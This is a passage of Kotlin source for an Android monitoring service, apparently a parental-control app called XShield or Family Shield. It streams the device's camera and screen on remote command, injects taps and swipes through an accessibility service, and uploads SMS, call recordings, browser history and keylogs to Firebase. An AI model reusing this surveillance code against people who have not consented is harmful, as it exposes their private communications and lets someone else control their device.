        streamRequestListener = streamRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                if (!snapshot.exists()) {
                    stopCameraStream()
                    stopScreenShareStream()
                    return
                }
                val active = snapshot.child("active").getValue(Boolean::class.java) ?: false
                val type = snapshot.child("type").value?.toString() ?: "camera"
                val requestedAt = snapshot.child("requestedAt").getValue(Long::class.java) ?: 0L
                
                if (active) {
                    val isNewRequest = requestedAt > lastStreamRequestedAt
                    if (isNewRequest) {
                        lastStreamRequestedAt = requestedAt
                        stopCameraStream()
                        stopScreenShareStream()
                    }
                    
                    if (type == "camera" || type == "camera_front" || type == "camera_back") {
                        if (!isCameraRunning || currentCameraType != type) {
                            currentCameraType = type
                            startCameraStream(devId, type)
                        }
                    } else if (type == "screen") {
                        if (!isScreenSharing) {
                            requestScreenCaptureConsent()
                        }
                    }
                } else {
                    stopCameraStream()
                    stopScreenShareStream()
                    currentCameraType = null
                }
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
    }

    private fun startListeningToGestureCommands() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || rtdbGestureListener != null) return

        val webRtcDb = FirebaseConfigManager.getWebRtcDb()
        val gestureRef = webRtcDb.getReference("commands/$devId/gestures")
        rtdbGestureListener = gestureRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                if (!snapshot.exists()) return
                for (child in snapshot.children) {
                    val action = child.child("action").value?.toString()
                    if (action == "tap") {
                        val xVal = child.child("x").value
                        val yVal = child.child("y").value
                        val x = when (xVal) {
                            is Number -> xVal.toFloat()
                            else -> null
                        }
                        val y = when (yVal) {
                            is Number -> yVal.toFloat()
                            else -> null
                        }
                        if (x != null && y != null) {
                            handler.post {
                                XShieldAccessibilityService.instance?.injectTap(x, y)
                            }
                        }
                    } else if (action == "swipe") {
                        val startXVal = child.child("startX").value
                        val startYVal = child.child("startY").value
                        val endXVal = child.child("endX").value
                        val endYVal = child.child("endY").value
                        val durationVal = child.child("duration").value
                        
                        val startX = when (startXVal) {
                            is Number -> startXVal.toFloat()
                            else -> null
                        }
                        val startY = when (startYVal) {
                            is Number -> startYVal.toFloat()
                            else -> null
                        }
                        val endX = when (endXVal) {
                            is Number -> endXVal.toFloat()
                            else -> null
                        }
                        val endY = when (endYVal) {
                            is Number -> endYVal.toFloat()
                            else -> null
                        }
                        val duration = when (durationVal) {
                            is Number -> durationVal.toLong()
                            else -> 300L
                        }
                        if (startX != null && startY != null && endX != null && endY != null) {
                            handler.post {
                                XShieldAccessibilityService.instance?.injectSwipe(startX, startY, endX, endY, duration)
                            }
                        }
                    } else if (action == "system_action") {
                        val type = child.child("type").value?.toString()
                        if (type != null) {
                            handler.post {
                                XShieldAccessibilityService.instance?.performSystemAction(type)
                            }
                        }
                    }
                    child.ref.removeValue()
                }
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
    }


    private fun restoreForegroundType() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fgsType = getActiveFgsType()
            try {
                startForeground(NOTIF_ID, buildNotification(), fgsType)
            } catch (e: Exception) {
                android.util.Log.e("XShield", "Failed to restore FGS types, falling back to dataSync: ${e.message}")
                try {
                    startForeground(NOTIF_ID, buildNotification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
                } catch (ex: Exception) {
                    ex.printStackTrace()
                }
            }
        }
    }

    private fun startCameraStream(devId: String, cameraType: String = "camera_front") {
        try {
            // Aggressively stop/release any existing camera stream instances
            stopCameraStream()
        } catch (e: Exception) {}

        isCameraRunning = true
        isUploadingFrame = false

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fgsType = ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            try {
                startForeground(NOTIF_ID, buildNotification(), fgsType)
            } catch (e: Exception) {
                android.util.Log.e("XShield", "Failed starting camera FGS, falling back to dataSync: ${e.message}")
                try {
                    startForeground(NOTIF_ID, buildNotification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
                } catch (ex: Exception) {}
            }
        }

        // Use low-latency WebRTC for front/rear camera streaming
        com.example.xshield.childagent.webrtc.WebRtcStreamManager.startStream(
            this, devId, cameraType
        )
    }

    private fun proceedWithCameraOpen(devId: String, cameraType: String) {
        if (!isCameraRunning) return
        
        val cameraManager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
        try {
            val desiredFacing = if (cameraType == "camera_back") {
                android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK
            } else {
                android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
            }
            val cameraId = cameraManager.cameraIdList.firstOrNull { id ->
                val chars = cameraManager.getCameraCharacteristics(id)
                val facing = chars.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING)
                facing == desiredFacing
            } ?: cameraManager.cameraIdList.firstOrNull { id ->
                val chars = cameraManager.getCameraCharacteristics(id)
                val facing = chars.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING)
                facing == android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT
            } ?: cameraManager.cameraIdList.firstOrNull() ?: return
            
            if (androidx.core.content.ContextCompat.checkSelfPermission(this, Manifest.permission.CAMERA) != PackageManager.PERMISSION_GRANTED) {
                isCameraRunning = false
                updateCommandStatus("stream", "error", "Camera permission missing")
                return
            }
            
            cameraManager.openCamera(cameraId, object : android.hardware.camera2.CameraDevice.StateCallback() {
                override fun onOpened(camera: android.hardware.camera2.CameraDevice) {
                    cameraDevice = camera
                    setupCameraSession(devId, cameraId)
                }
                override fun onDisconnected(camera: android.hardware.camera2.CameraDevice) {
                    stopCameraStream()
                }
                override fun onError(camera: android.hardware.camera2.CameraDevice, error: Int) {
                    android.util.Log.e("XShield", "Camera open error: $error")
                    updateCommandStatus("stream", "error", "Camera failed to open, error code: $error")
                    stopCameraStream()
                }
            }, null)
        } catch (e: Exception) {
            e.printStackTrace()
            isCameraRunning = false
            updateCommandStatus("stream", "error", "Exception opening camera: ${e.message}")
        }
    }


    private fun yuvToJpeg(image: android.media.Image, quality: Int): ByteArray {
        val width = image.width
        val height = image.height

        val nv21 = ByteArray(width * height * 3 / 2)

        val yPlane = image.planes[0]
        val uPlane = image.planes[1]
        val vPlane = image.planes[2]

        val yBuffer = yPlane.buffer
        val uBuffer = uPlane.buffer
        val vBuffer = vPlane.buffer

        val yRowStride = yPlane.rowStride
        val uRowStride = uPlane.rowStride
        val vRowStride = vPlane.rowStride

        val uPixelStride = uPlane.pixelStride
        val vPixelStride = vPlane.pixelStride

        // Copy Y channel row-by-row to ignore row padding stride
        var nvIndex = 0
        val yRowBytes = width
        val yRowTemp = ByteArray(yRowBytes)
        for (row in 0 until height) {
            yBuffer.position(row * yRowStride)
            val bytesToRead = minOf(yRowBytes, yBuffer.remaining())
            if (bytesToRead > 0) {
                yBuffer.get(yRowTemp, 0, bytesToRead)
                System.arraycopy(yRowTemp, 0, nv21, nvIndex, bytesToRead)
            }
            nvIndex += yRowBytes
        }

        // Copy U and V channels (interleaved as VU)
        var uvOffset = width * height
        val uvWidth = width / 2
        val uvHeight = height / 2

        val uCapacity = uBuffer.limit()
        val vCapacity = vBuffer.limit()

        for (row in 0 until uvHeight) {
            for (col in 0 until uvWidth) {
                val vIndex = row * vRowStride + col * vPixelStride
                val uIndex = row * uRowStride + col * uPixelStride

                // NV21 interleaves V then U
                if (vIndex < vCapacity) {
                    nv21[uvOffset++] = vBuffer.get(vIndex)
                } else {
                    nv21[uvOffset++] = 0
                }
                if (uIndex < uCapacity) {
                    nv21[uvOffset++] = uBuffer.get(uIndex)
                } else {
                    nv21[uvOffset++] = 0
                }
            }
        }

        val yuvImage = android.graphics.YuvImage(nv21, android.graphics.ImageFormat.NV21, width, height, null)
        val out = java.io.ByteArrayOutputStream()
        yuvImage.compressToJpeg(android.graphics.Rect(0, 0, width, height), quality, out)
        return out.toByteArray()
    }


    private fun setupCameraSession(devId: String, cameraId: String) {
        val camera = cameraDevice ?: return
        val cameraManager = getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
        try {
            val characteristics = cameraManager.getCameraCharacteristics(cameraId)
            val map = characteristics.get(android.hardware.camera2.CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
            val sizes = map?.getOutputSizes(android.graphics.ImageFormat.YUV_420_888)
            
            // Choose the smallest supported size >= 320x240 to optimize bandwidth and CPU usage
            val chosenSize = sizes?.filter { it.width >= 320 && it.height >= 240 }
                ?.minByOrNull { it.width * it.height }
                ?: sizes?.firstOrNull()
                ?: android.util.Size(320, 240)
                
            val width = chosenSize.width
            val height = chosenSize.height
            
            android.util.Log.d("XShield", "Configuring camera stream at: ${width}x${height} for cameraId: $cameraId")

            // Using universally supported YUV_420_888 instead of JPEG for repeating preview requests
            cameraImageReader = android.media.ImageReader.newInstance(width, height, android.graphics.ImageFormat.YUV_420_888, 2)
            
            var lastFrameTime = 0L
            cameraImageReader?.setOnImageAvailableListener({ reader ->
                val image = try { reader.acquireLatestImage() } catch (e: Exception) { null } ?: return@setOnImageAvailableListener
                val now = System.currentTimeMillis()
                
                // Stuck Guard: If uploading flag gets stuck (e.g. connection dropout), force reset after 5s
                if (isUploadingFrame && now - lastFrameTime > 5000L) {
                    isUploadingFrame = false
                }

                if (now - lastFrameTime >= 150L && !isUploadingFrame) {
                    isUploadingFrame = true
                    lastFrameTime = now
                    try {
                        val jpegBytes = yuvToJpeg(image, 50)
                        val b64 = android.util.Base64.encodeToString(jpegBytes, android.util.Base64.NO_WRAP)
                        
                        val sensorOrientation = try { characteristics.get(android.hardware.camera2.CameraCharacteristics.SENSOR_ORIENTATION) ?: 0 } catch (e: Exception) { 0 }
                        val facing = try { characteristics.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING) } catch (e: Exception) { null }
                        val isFront = (facing == android.hardware.camera2.CameraCharacteristics.LENS_FACING_FRONT)

                        // BUGFIX: the parent listens for live_stream on the WEBRTC project
                        // (XshieldRepository reads live_stream/$id from getWebRtcDb()). This used to
                        // write to the DEFAULT db, so camera frames never reached the parent.
                        // Routing through Routes guarantees writer and reader agree.
                        Routes.ref("live_stream/$devId").setValue(mapOf(
                            "frame" to b64,
                            "timestamp" to ServerValue.TIMESTAMP,
                            "type" to "camera",
                            "rotation" to sensorOrientation,
                            "isFront" to isFront
                        )).addOnCompleteListener {
                            isUploadingFrame = false
                        }
                    } catch (e: Exception) {
                        e.printStackTrace()
                        isUploadingFrame = false
                    }
                }
                image.close()
            }, null)
            
            val builder = camera.createCaptureRequest(android.hardware.camera2.CameraDevice.TEMPLATE_PREVIEW)
            builder.addTarget(cameraImageReader!!.surface)

            
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val sessionConfig = android.hardware.camera2.params.SessionConfiguration(
                    android.hardware.camera2.params.SessionConfiguration.SESSION_REGULAR,
                    listOf(android.hardware.camera2.params.OutputConfiguration(cameraImageReader!!.surface)),
                    androidx.core.content.ContextCompat.getMainExecutor(this@MonitoringService),
                    object : android.hardware.camera2.CameraCaptureSession.StateCallback() {
                        override fun onConfigured(session: android.hardware.camera2.CameraCaptureSession) {
                            cameraCaptureSession = session
                            try {
                                builder.set(android.hardware.camera2.CaptureRequest.CONTROL_AE_MODE, android.hardware.camera2.CaptureRequest.CONTROL_AE_MODE_ON)
                                session.setRepeatingRequest(builder.build(), null, null)
                            } catch (e: Exception) {
                                e.printStackTrace()
                            }
                        }
                        override fun onConfigureFailed(session: android.hardware.camera2.CameraCaptureSession) {
                            stopCameraStream()
                        }
                    }
                )
                camera.createCaptureSession(sessionConfig)
            } else {
                @Suppress("DEPRECATION")
                camera.createCaptureSession(listOf(cameraImageReader!!.surface), object : android.hardware.camera2.CameraCaptureSession.StateCallback() {
                    override fun onConfigured(session: android.hardware.camera2.CameraCaptureSession) {
                        cameraCaptureSession = session
                        try {
                            builder.set(android.hardware.camera2.CaptureRequest.CONTROL_AE_MODE, android.hardware.camera2.CaptureRequest.CONTROL_AE_MODE_ON)
                            session.setRepeatingRequest(builder.build(), null, null)
                        } catch (e: Exception) {
                            e.printStackTrace()
                        }
                    }
                    override fun onConfigureFailed(session: android.hardware.camera2.CameraCaptureSession) {
                        stopCameraStream()
                    }
                }, null)
            }
        } catch (e: Exception) {
            e.printStackTrace()
            stopCameraStream()
        }
    }

    private fun stopCameraStream() {
        isCameraRunning = false
        isUploadingFrame = false
        currentCameraType = null
        
        com.example.xshield.childagent.webrtc.WebRtcStreamManager.stopStream()

        try {
            cameraCaptureSession?.stopRepeating()
            cameraCaptureSession?.close()
        } catch (e: Exception) {}
        cameraCaptureSession = null
        
        try {
            cameraDevice?.close()
        } catch (e: Exception) {}
        cameraDevice = null
        
        cameraImageReader?.close()
        cameraImageReader = null

        restoreForegroundType()
    }

    /**
     * Brings up the system screen-capture consent screen. OEMs like OPPO/Xiaomi/Vivo block an app
     * from launching an activity directly from the background, so the consent dialog never appears
     * and screen share silently fails. A full-screen-intent notification is exempt from that block,
     * so we fire one as a reliable fallback alongside the direct launch.
     */
    private fun requestScreenCaptureConsent() {
        updateCommandStatus("stream", "starting", "Requesting screen-capture permission on the child device…")
        // 1. Direct launch — works when "Display over other apps" is granted.
        try { XShieldAccessibilityService.launchScreenShareHelper(this) } catch (e: Exception) {}
        // 2. Full-screen-intent notification fallback (bypasses background-activity-launch blocks).
        try {
            val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
            // A HIGH-importance channel is required for the full-screen intent to actually pop up.
            val consentChannel = "xshield_screen_consent"
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val ch = NotificationChannel(consentChannel, "Screen Share", NotificationManager.IMPORTANCE_HIGH)
                ch.setSound(null, null)
                nm.createNotificationChannel(ch)
            }
            val activityIntent = Intent(this, ScreenShareHelperActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_CLEAR_TOP)
            }
            val pi = android.app.PendingIntent.getActivity(
                this, 3003, activityIntent,
                android.app.PendingIntent.FLAG_UPDATE_CURRENT or android.app.PendingIntent.FLAG_IMMUTABLE
            )
            val notif = NotificationCompat.Builder(this, consentChannel)
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .setContentTitle("Family Shield")
                .setContentText("Tap to allow live screen view")
                .setPriority(NotificationCompat.PRIORITY_HIGH)
                .setCategory(NotificationCompat.CATEGORY_CALL)
                .setFullScreenIntent(pi, true)
                .setAutoCancel(true)
                .build()
            nm.notify(7001, notif)
        } catch (e: Exception) {
            android.util.Log.e("XShield", "screen consent notification failed", e)
        }
    }

    private fun startScreenShareStream(resultCode: Int, data: Intent) {
        if (isScreenSharing) return
        isScreenSharing = true
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val fgsType = ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION or ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            try {
                startForeground(NOTIF_ID, buildNotification(), fgsType)
            } catch (e: Exception) {
                android.util.Log.e("XShield", "Failed starting screenshare FGS, falling back to dataSync: ${e.message}")
                try {
                    startForeground(NOTIF_ID, buildNotification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
                } catch (ex: Exception) {}
            }
        }

        val dId = fetchDeviceId()
        com.example.xshield.childagent.webrtc.WebRtcStreamManager.startStream(
            this, dId, "screen", resultCode, data
        )
    }


    private fun stopScreenShareStream() {
        isScreenSharing = false
        isUploadingScreenFrame = false
        
        com.example.xshield.childagent.webrtc.WebRtcStreamManager.stopStream()

        restoreForegroundType()
    }

    private fun associateCallRecordWithLog(devId: String, fileName: String, hostingerFileId: Int, attempt: Int = 1) {
        val recordTime = parseCallRecordTimestamp(fileName) ?: return
        val recordNumber = parseCallRecordNumber(fileName) ?: ""
        
        android.util.Log.d("XShield", "associateCallRecordWithLog (attempt $attempt): Matching recordTime=$recordTime, recordNumber=$recordNumber, fileId=$hostingerFileId")
        
        // Push the latest system call log entries to Firebase first to ensure we have the record to match
        syncCallLogData()
        
        // 1. Match and update in RTDB live_call_logs
        val syncDb = FirebaseConfigManager.getSyncDb()
        val rtdbRef = syncDb.getReference("live_call_logs/$devId")
        rtdbRef.addListenerForSingleValueEvent(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                var bestMatchId: String? = null
                var minDiff = 60000L // 60 seconds limit
                
                if (snapshot.exists()) {
                    for (child in snapshot.children) {
                        val logNumber = child.child("number").value?.toString() ?: ""
                        val logDate = child.child("date").getValue(Long::class.java) ?: 0L
                        
                        if (isNumberBlocked(normalizePhoneNumber(recordNumber), logNumber)) {
                            val diff = Math.abs(logDate - recordTime)
                            if (diff < minDiff) {
                                minDiff = diff
                                bestMatchId = child.key
                            }
                        }
                    }
                }
                
                if (bestMatchId != null) {
                    android.util.Log.d("XShield", "associateCallRecordWithLog: RTDB match found: $bestMatchId")
                    rtdbRef.child(bestMatchId).child("hostingerFileId").setValue(hostingerFileId)
                } else if (attempt < 3) {
                    android.util.Log.d("XShield", "associateCallRecordWithLog: No RTDB call log match found on attempt $attempt, retrying in 5s...")
                    handler.postDelayed({
                        associateCallRecordWithLog(devId, fileName, hostingerFileId, attempt + 1)
                    }, 5000L)
                    return
                } else {
                    android.util.Log.d("XShield", "associateCallRecordWithLog: No RTDB call log match found after all attempts")
                }
            }
            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
        
        // 2. Match and update in Firestore
        val syncFirestore = FirebaseConfigManager.getSyncFirestore()
        val firestoreRef = syncFirestore.collection("devices").document(devId).collection("calls")
        firestoreRef.get().addOnSuccessListener { querySnapshot ->
            var bestMatchDocId: String? = null
            var minDiff = 60000L // 60 seconds limit
            
            for (doc in querySnapshot.documents) {
                val logNumber = doc.getString("number") ?: ""
                val logDate = doc.getLong("date") ?: 0L
                
                if (isNumberBlocked(normalizePhoneNumber(recordNumber), logNumber)) {
                    val diff = Math.abs(logDate - recordTime)
                    if (diff < minDiff) {
                        minDiff = diff
                        bestMatchDocId = doc.id
                    }
                }
            }
            
            if (bestMatchDocId != null) {
                android.util.Log.d("XShield", "associateCallRecordWithLog: Firestore match found: $bestMatchDocId")
                firestoreRef.document(bestMatchDocId).update("hostingerFileId", hostingerFileId)
            }
        }.addOnFailureListener { e ->
            android.util.Log.e("XShield", "associateCallRecordWithLog Firestore lookup failed", e)
        }
    }

    private fun parseCallRecordTimestamp(fileName: String): Long? {
        try {
            if (!fileName.startsWith("CallRecord_")) return null
            val cleanName = fileName.removeSuffix(".m4a")
            val parts = cleanName.split("_")
            if (parts.size >= 3) {
                val dateStr = "${parts[1]}_${parts[2]}"
                val parser = java.text.SimpleDateFormat("yyyyMMdd_HHmmss", java.util.Locale.getDefault())
                return parser.parse(dateStr)?.time
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "parseCallRecordTimestamp error: $fileName", e)
        }
        return null
    }

    private fun parseCallRecordNumber(fileName: String): String? {
        try {
            if (!fileName.startsWith("CallRecord_")) return null
            val cleanName = fileName.removeSuffix(".m4a")
            val parts = cleanName.split("_")
            if (parts.size >= 4) {
                return parts[3]
            }
        } catch (e: Exception) {
            android.util.Log.e("XShield", "parseCallRecordNumber error: $fileName", e)
        }
        return null
    }

    private fun unregisterSmsObserver() {
        try {
            smsObserver?.let {
                contentResolver.unregisterContentObserver(it)
                smsObserver = null
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun unregisterCallLogObserver() {
        try {
            callLogObserver?.let {
                contentResolver.unregisterContentObserver(it)
                callLogObserver = null
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun unregisterBlockedNumbersObserver() {
        try {
            blockedNumbersObserver?.let {
                contentResolver.unregisterContentObserver(it)
                blockedNumbersObserver = null
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun startListeningToAssembleCommand() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank() || rtdbAssembleModeListener != null) return

        val assembleRef = rtdb.getReference("commands/$devId/assembleMode")
        rtdbAssembleModeListener = assembleRef.addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(snapshot: com.google.firebase.database.DataSnapshot) {
                val active = snapshot.getValue(Boolean::class.java) ?: true
                setAssembleModeState(active)
            }

            override fun onCancelled(error: com.google.firebase.database.DatabaseError) {}
        })
    }

    private fun setAssembleModeState(active: Boolean) {
        val safeContext = ContextCompat.createDeviceProtectedStorageContext(this@MonitoringService) ?: this@MonitoringService
        val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
        
        val changed = (isAssembleModeActive != active)
        isAssembleModeActive = active
        prefs.edit().putBoolean("is_monitoring_active", active).apply()
        
        if (initializeFirebase()) {
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                rtdb.getReference("status/$devId/assembleMode").setValue(active)
            }
        }
        
        if (active) {
            android.util.Log.d("XShield", "Assemble Mode: ON. Enabling advanced monitoring modules.")
            startLocationUpdates()
            handler.removeCallbacks(liveUpdateRunnable)
            handler.post(liveUpdateRunnable)
            
            registerSmsObserver()
            registerCallLogObserver()
            registerBlockedNumbersObserver()
            
            if (dynamicSmsReceiver == null && hasPermission(Manifest.permission.RECEIVE_SMS)) {
                try {
                    dynamicSmsReceiver = SmsReceiver()
                    val filter = IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION).apply {
                        priority = 999
                    }
                    registerReceiver(dynamicSmsReceiver, filter)
                } catch (e: Exception) { e.printStackTrace() }
            }
            
            handler.removeCallbacks(presenceHeartbeatRunnable)
            handler.post(presenceHeartbeatRunnable)
            
            if (changed) {
                executor.execute {
                    syncAllData()
                    pushLiveTelemetry()
                }
            }
        } else {
            android.util.Log.d("XShield", "Assemble Mode: OFF. Suspending advanced monitoring modules.")
            locationEngine?.stopTracking()
            handler.removeCallbacks(liveUpdateRunnable)
            
            unregisterSmsObserver()
            unregisterCallLogObserver()
            unregisterBlockedNumbersObserver()
            
            if (dynamicSmsReceiver != null) {
                try {
                    unregisterReceiver(dynamicSmsReceiver)
                    dynamicSmsReceiver = null
                } catch (e: Exception) { e.printStackTrace() }
            }
            
            handler.removeCallbacks(presenceHeartbeatRunnable)
            handler.postDelayed(presenceHeartbeatRunnable, 15 * 60 * 1000L)
            
            if (initializeFirebase()) {
                val devId = fetchDeviceId()
                if (devId.isNotBlank()) {
                    rtdb.getReference("status/$devId/monitoringStatus").setValue("Standby")
                }
            }
        }
    }

    private fun getDynamicSyncIntervalMs(): Long {
        if (!isAssembleModeActive) {
            return 15 * 60 * 1000L // 15 minutes
        }
        val batteryLevel = getBatteryLevel()
        val isCharging = isBatteryCharging()
        val network = getNetworkType()
        
        if (batteryLevel < 20 && !isCharging) {
            return 5 * 60 * 1000L // 5 minutes
        }
        if (network == "Mobile Data") {
            return 3 * 60 * 1000L // 3 minutes
        }
        return 60 * 1000L // 1 minute
    }

    private fun queueOfflineLog(type: String, payload: Map<String, Any>) {
        executor.execute {
            try {
                val db = com.example.xshield.childagent.data.AppDatabase.getDatabase(this)
                val dao = db.offlineLogDao()
                val json = org.json.JSONObject(payload).toString()
                dao.insert(com.example.xshield.childagent.data.OfflineLog(
                    logType = type,
                    payloadJson = json,
                    timestamp = System.currentTimeMillis()
                ))
                android.util.Log.d("XShield", "Queued offline log of type $type locally.")
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    private fun syncOfflineLogs() {
        if (!initializeFirebase()) return
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        
        executor.execute {
            try {
                val db = com.example.xshield.childagent.data.AppDatabase.getDatabase(this)
                val dao = db.offlineLogDao()
                val unsynced = dao.getUnsyncedLogs()
                if (unsynced.isEmpty()) return@execute
                
                android.util.Log.d("XShield", "syncOfflineLogs: Found ${unsynced.size} unsynced local logs. Syncing to Firebase...")
                val syncedIds = mutableListOf<Long>()
                
                val firestoreDb = FirebaseConfigManager.getSyncFirestore()
                val batch = firestoreDb.batch()
                
                unsynced.forEach { log ->
                    try {
                        val payload = org.json.JSONObject(log.payloadJson)
                        val map = mutableMapOf<String, Any>()
                        val keys = payload.keys()
                        while (keys.hasNext()) {
                            val key = keys.next()
                            map[key] = payload.get(key)
                        }
                        
                        val docId = map["id"]?.toString() ?: log.id.toString()
                        val colName = when (log.logType) {
                            "sms" -> "sms"
                            "call" -> "calls"
                            "browser_history" -> "browser_history"
                            else -> "keylogs"
                        }
                        
                        val docRef = firestoreDb.collection("devices")
                            .document(devId)
                            .collection(colName)
                            .document(docId)
                        
                        batch.set(docRef, map, com.google.firebase.firestore.SetOptions.merge())
                        syncedIds.add(log.id)
                    } catch (ex: Exception) {
                        ex.printStackTrace()
                    }
                }
                
                if (syncedIds.isNotEmpty()) {
                    batch.commit().addOnSuccessListener {
                        executor.execute {
                            dao.deleteLogs(syncedIds)
                            android.util.Log.d("XShield", "syncOfflineLogs: Successfully uploaded and cleared ${syncedIds.size} local logs.")
                        }
                    }
                }
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }
}

